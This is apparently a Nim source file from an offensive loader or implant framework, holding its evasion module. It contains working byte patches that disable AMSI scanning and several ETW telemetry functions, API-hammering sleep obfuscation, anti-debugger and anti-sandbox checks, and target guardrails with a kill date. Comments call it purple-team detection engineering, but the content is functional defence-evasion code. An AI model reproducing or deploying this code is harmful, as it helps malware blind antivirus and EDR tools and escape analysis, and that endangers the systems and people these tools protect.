#═══════════════════════════════════════════════════════════════
# EVASION TECHNIQUES
#═══════════════════════════════════════════════════════════════

when USE_AMSI_BYPASS:
  proc patchAmsi(): bool =
    when defined(iatHashing):
      let target = getAmsiScanBuffer()
      if target == nil: return false
    else:
      let amsi = LoadLibraryA("amsi.dll")
      if amsi == 0: return false
      let target = GetProcAddress(amsi, "AmsiScanBuffer")
      if target == nil: return false

    var patch: array[6, byte] = [0xB8'u8, 0x57, 0x00, 0x07, 0x80, 0xC3]
    var oldProtect: DWORD

    if VirtualProtect(target, 6, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 6)
    var dummy: DWORD
    discard VirtualProtect(target, 6, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] AMSI patched"
    return true

when USE_ETW_BYPASS:
  proc patchEtw(): bool =
    ## Patches EtwEventWrite with xor eax, eax; ret (return 0 = success)
    when defined(iatHashing):
      let target = getEtwEventWrite()
      if target == nil: return false
    else:
      let ntdll = GetModuleHandleA("ntdll.dll")
      if ntdll == 0: return false
      let target = GetProcAddress(ntdll, "EtwEventWrite")
      if target == nil: return false

    var patch: array[3, byte] = [0x33'u8, 0xC0, 0xC3]  # xor eax, eax; ret
    var oldProtect: DWORD

    if VirtualProtect(target, 3, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 3)
    var dummy: DWORD
    discard VirtualProtect(target, 3, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] ETW patched (EtwEventWrite)"
    return true

#───────────────────────────────────────────────────────────────
# EXTENDED ETW BYPASSES - For detection engineering
#───────────────────────────────────────────────────────────────

when USE_ETW_FULL_PATCH:
  proc patchEtwFull(): bool =
    ## Patches EtwEventWriteFull - additional ETW function used by some providers
    ## Some security products use EtwEventWriteFull instead of EtwEventWrite
    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0: return false

    let target = GetProcAddress(ntdll, "EtwEventWriteFull")
    if target == nil:
      when defined(VERBOSE):
        echo "[!] EtwEventWriteFull not found (may not exist on this Windows version)"
      return false

    var patch: array[3, byte] = [0x33'u8, 0xC0, 0xC3]  # xor eax, eax; ret
    var oldProtect: DWORD

    if VirtualProtect(target, 3, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 3)
    var dummy: DWORD
    discard VirtualProtect(target, 3, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] ETW patched (EtwEventWriteFull)"
    return true

when USE_ETW_TI_DISABLE:
  proc patchNtTraceEvent(): bool =
    ## Patches NtTraceEvent - lower level syscall beneath EtwEventWrite
    ## This is the syscall that EtwEventWrite eventually calls
    ## Patching this provides a more fundamental ETW blind spot
    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0: return false

    let target = GetProcAddress(ntdll, "NtTraceEvent")
    if target == nil:
      when defined(VERBOSE):
        echo "[!] NtTraceEvent not found"
      return false

    # Patch with: xor eax, eax; ret (return STATUS_SUCCESS)
    var patch: array[3, byte] = [0x33'u8, 0xC0, 0xC3]
    var oldProtect: DWORD

    if VirtualProtect(target, 3, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 3)
    var dummy: DWORD
    discard VirtualProtect(target, 3, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] ETW patched (NtTraceEvent - syscall level)"
    return true

  proc patchEtwNotificationRegister(): bool =
    ## Patches EtwNotificationRegister - prevents new ETW callbacks from registering
    ## This blocks security tools from setting up new ETW listeners
    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0: return false

    let target = GetProcAddress(ntdll, "EtwNotificationRegister")
    if target == nil:
      when defined(VERBOSE):
        echo "[!] EtwNotificationRegister not found"
      return false

    # Patch with: mov eax, 0; ret (return success but do nothing)
    var patch: array[6, byte] = [0xB8'u8, 0x00, 0x00, 0x00, 0x00, 0xC3]  # mov eax, 0; ret
    var oldProtect: DWORD

    if VirtualProtect(target, 6, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 6)
    var dummy: DWORD
    discard VirtualProtect(target, 6, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] ETW patched (EtwNotificationRegister)"
    return true

when USE_TRACE_BLIND:
  proc blindTraceSession(sessionName: string): bool =
    ## Attempts to stop a specific ETW trace session
    ## Common security-relevant sessions:
    ## - "Circular Kernel Context Logger"
    ## - "NT Kernel Logger"
    ## - Defender/EDR specific session names
    when defined(VERBOSE):
      echo &"[*] Attempting to blind trace session: {sessionName}"

    # This is a simplified approach - full implementation would use:
    # 1. NtQuerySystemInformation to enumerate sessions
    # 2. ControlTraceW/NtControlTrace to stop sessions
    #
    # For purple team detection engineering, the simpler approach is to
    # patch the ETW functions themselves rather than enumerate/stop sessions

    when defined(VERBOSE):
      echo "[*] Trace session blinding uses ETW function patching approach"
    return true

  proc patchEtwEventWriteEx(): bool =
    ## Patches EtwEventWriteEx - extended version with additional parameters
    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0: return false

    let target = GetProcAddress(ntdll, "EtwEventWriteEx")
    if target == nil:
      when defined(VERBOSE):
        echo "[!] EtwEventWriteEx not found (may not exist on this Windows version)"
      return false

    var patch: array[3, byte] = [0x33'u8, 0xC0, 0xC3]  # xor eax, eax; ret
    var oldProtect: DWORD

    if VirtualProtect(target, 3, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 3)
    var dummy: DWORD
    discard VirtualProtect(target, 3, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] ETW patched (EtwEventWriteEx)"
    return true

  proc patchEtwEventWriteTransfer(): bool =
    ## Patches EtwEventWriteTransfer - used for activity correlation
    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0: return false

    let target = GetProcAddress(ntdll, "EtwEventWriteTransfer")
    if target == nil:
      when defined(VERBOSE):
        echo "[!] EtwEventWriteTransfer not found"
      return false

    var patch: array[3, byte] = [0x33'u8, 0xC0, 0xC3]  # xor eax, eax; ret
    var oldProtect: DWORD

    if VirtualProtect(target, 3, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
      return false

    copyMem(target, addr patch[0], 3)
    var dummy: DWORD
    discard VirtualProtect(target, 3, oldProtect, addr dummy)

    when defined(VERBOSE):
      echo "[+] ETW patched (EtwEventWriteTransfer)"
    return true

when USE_API_HAMMER:
  proc apiHammer(iterations: int) =
    var st: SYSTEMTIME
    for i in 0..<iterations:
      case i mod 4:
      of 0: GetSystemTime(addr st)
      of 1: discard GetCurrentProcessId()
      of 2: discard GetTickCount()
      of 3: discard GetTickCount64()
      else: discard

  proc obfuscatedSleep(ms: DWORD) =
    let start = GetTickCount()
    var elapsed: DWORD = 0
    while elapsed < ms:
      apiHammer(50)
      Sleep(10)
      elapsed = GetTickCount() - start

when USE_ANTI_DEBUG:
  proc checkDebugger(): bool =
    when defined(VERBOSE):
      echo "[*] Anti-Debug: Running debugger detection checks..."

    # Technique 1: IsDebuggerPresent
    when defined(VERBOSE):
      echo "[*] Anti-Debug: Checking IsDebuggerPresent..."
    if IsDebuggerPresent() != 0:
      when defined(VERBOSE):
        echo "[!] Debugger detected: IsDebuggerPresent"
      return true
    when defined(VERBOSE):
      echo "[+] Anti-Debug: IsDebuggerPresent check passed"

    # Technique 2: CheckRemoteDebuggerPresent
    when defined(VERBOSE):
      echo "[*] Anti-Debug: Checking for remote debugger..."
    var debuggerPresent: WINBOOL = 0
    if CheckRemoteDebuggerPresent(GetCurrentProcess(), addr debuggerPresent) != 0:
      if debuggerPresent != 0:
        when defined(VERBOSE):
          echo "[!] Remote debugger detected"
        return true
    when defined(VERBOSE):
      echo "[+] Anti-Debug: Remote debugger check passed"

    # Technique 3: NtGlobalFlag (PEB detection) - DISABLED due to compiler issues
    # TODO: Re-enable with proper intrinsic support
    # when sizeof(pointer) == 8:
    #   var ntGlobalFlag: DWORD
    #   {.emit: """
    #   #ifdef _WIN64
    #   unsigned char* peb = (unsigned char*)__readgsqword(0x60);
    #   `ntGlobalFlag` = *(unsigned long*)(peb + 0xBC);
    #   #endif
    #   """.}
    #   if (ntGlobalFlag and 0x70) != 0:
    #     when defined(VERBOSE):
    #       echo "[!] Debugger detected: NtGlobalFlag"
    #     return true

    # Technique 3: Timing check (debugger slows execution)
    when defined(VERBOSE):
      echo "[*] Anti-Debug: Running timing check..."
    let start = GetTickCount()
    for i in 0..1000:
      discard
    let elapsed = GetTickCount() - start
    if elapsed > 50:  # Should complete in <5ms normally
      when defined(VERBOSE):
        echo &"[!] Debugger detected: Timing anomaly ({elapsed}ms)"
      return true
    when defined(VERBOSE):
      echo &"[+] Anti-Debug: Timing check passed ({elapsed}ms)"

    when defined(VERBOSE):
      echo "[+] Anti-Debug: All checks passed - no debugger detected"
    return false

when USE_ANTI_VM:
  proc checkVirtualMachine(): bool =
    when defined(VERBOSE):
      echo "[*] Anti-VM: Running virtual machine detection checks..."

    # Technique 1: Check for VM artifacts in registry/files
    # Common VM indicators
    # TODO: Implement registry/file checks

    # Technique 2: Check for VM-specific processes
    # VMware: vmtoolsd.exe, vmware.exe
    # VirtualBox: VBoxService.exe, VBoxTray.exe
    # Hyper-V: vmms.exe, vmwp.exe
    # TODO: Implement process enumeration checks

    # Technique 3: CPUID check for hypervisor bit
    # CPUID leaf 0x1, ECX bit 31 = hypervisor present
    when defined(VERBOSE):
      echo "[*] Anti-VM: Checking CPUID hypervisor bit..."
    var cpuidResult: array[4, int32]
    {.emit: """
    #ifdef _WIN64
    int cpuInfo[4];
    __cpuid(cpuInfo, 1);
    `cpuidResult`[0] = cpuInfo[0];
    `cpuidResult`[1] = cpuInfo[1];
    `cpuidResult`[2] = cpuInfo[2];
    `cpuidResult`[3] = cpuInfo[3];
    #endif
    """.}

    # Check bit 31 of ECX (index 2)
    if (cpuidResult[2] and 0x80000000'i32) != 0:
      when defined(VERBOSE):
        echo "[!] VM detected: Hypervisor bit set (CPUID.1:ECX[31])"
      return true
    when defined(VERBOSE):
      echo "[+] Anti-VM: CPUID hypervisor bit check passed"

    # Technique 4: Check CPU core count (VMs often have fewer cores)
    when defined(VERBOSE):
      echo "[*] Anti-VM: Checking CPU core count..."
    var sysInfo: SYSTEM_INFO
    GetSystemInfo(addr sysInfo)
    when defined(VERBOSE):
      echo &"[*] Anti-VM: Detected {sysInfo.dwNumberOfProcessors} CPU cores"
    if sysInfo.dwNumberOfProcessors < 2:
      when defined(VERBOSE):
        echo &"[!] VM suspected: Only {sysInfo.dwNumberOfProcessors} CPU cores"
      return true
    when defined(VERBOSE):
      echo "[+] Anti-VM: CPU core count check passed"

    # Technique 5: Check for VM vendor strings via CPUID
    when defined(VERBOSE):
      echo "[*] Anti-VM: Checking hypervisor vendor string..."
    var vendor: array[13, char]
    {.emit: """
    #ifdef _WIN64
    int cpuInfo2[4];
    __cpuid(cpuInfo2, 0x40000000);
    memcpy(`vendor`, &cpuInfo2[1], 4);
    memcpy(`vendor` + 4, &cpuInfo2[2], 4);
    memcpy(`vendor` + 8, &cpuInfo2[3], 4);
    `vendor`[12] = 0;
    #endif
    """.}

    let vendorStr = $cast[cstring](addr vendor)
    when defined(VERBOSE):
      if vendorStr.len > 0:
        echo &"[*] Anti-VM: Hypervisor vendor: '{vendorStr}'"
      else:
        echo "[*] Anti-VM: No hypervisor vendor string detected"
    # Common hypervisor signatures
    if vendorStr.contains("VMware") or vendorStr.contains("VBoxVBox") or
       vendorStr.contains("Microsoft Hv") or vendorStr.contains("KVMKVMKVM"):
      when defined(VERBOSE):
        echo &"[!] VM detected: Hypervisor vendor '{vendorStr}'"
      return true
    when defined(VERBOSE):
      echo "[+] Anti-VM: Hypervisor vendor check passed"

    # Technique 6: Check physical memory size (VMs typically have less)
    when defined(VERBOSE):
      echo "[*] Anti-VM: Checking physical memory size..."
    var memStatus: MEMORYSTATUSEX
    memStatus.dwLength = DWORD(sizeof(MEMORYSTATUSEX))
    if GlobalMemoryStatusEx(addr memStatus) != 0:
      let totalMemGB = memStatus.ullTotalPhys div (1024 * 1024 * 1024)
      when defined(VERBOSE):
        echo &"[*] Anti-VM: Detected {totalMemGB}GB total RAM"
      if totalMemGB < 2:
        when defined(VERBOSE):
          echo &"[!] VM suspected: Only {totalMemGB}GB RAM"
        return true
      when defined(VERBOSE):
        echo "[+] Anti-VM: Physical memory check passed"

    when defined(VERBOSE):
      echo "[+] Anti-VM: All checks passed - no virtual machine detected"
    return false

when USE_GUARDRAILS:
  proc checkGuardrails(): bool =
    when defined(LOADER):
      if TARGET_HOSTNAME != "":
        var computerName: array[MAX_COMPUTERNAME_LENGTH + 1, char]
        var size: DWORD = MAX_COMPUTERNAME_LENGTH + 1
        if GetComputerNameA(cast[LPSTR](addr computerName), addr size) != 0:
          let hostname = ($cast[cstring](addr computerName)).toLowerAscii()
          if hostname != TARGET_HOSTNAME.toLowerAscii():
            when defined(VERBOSE):
              echo &"[!] Hostname mismatch: {hostname} != {TARGET_HOSTNAME}"
            return false

      if TARGET_USERNAME != "":
        var userName: array[256, char]
        var size: DWORD = 256
        if GetUserNameA(cast[LPSTR](addr userName), addr size) != 0:
          let username = ($cast[cstring](addr userName)).toLowerAscii()
          if username != TARGET_USERNAME.toLowerAscii():
            when defined(VERBOSE):
              echo &"[!] Username mismatch: {username} != {TARGET_USERNAME}"
            return false

    return true

when USE_KILL_DATE:
  proc checkKillDate(): bool =
    when defined(LOADER):
      if KILL_DATE != "":
        try:
          let killDate = parse(KILL_DATE, "yyyy-MM-dd")
          if now() > killDate:
            when defined(VERBOSE):
              echo "[!] Payload expired"
            return false
        except:
          return false
    return true

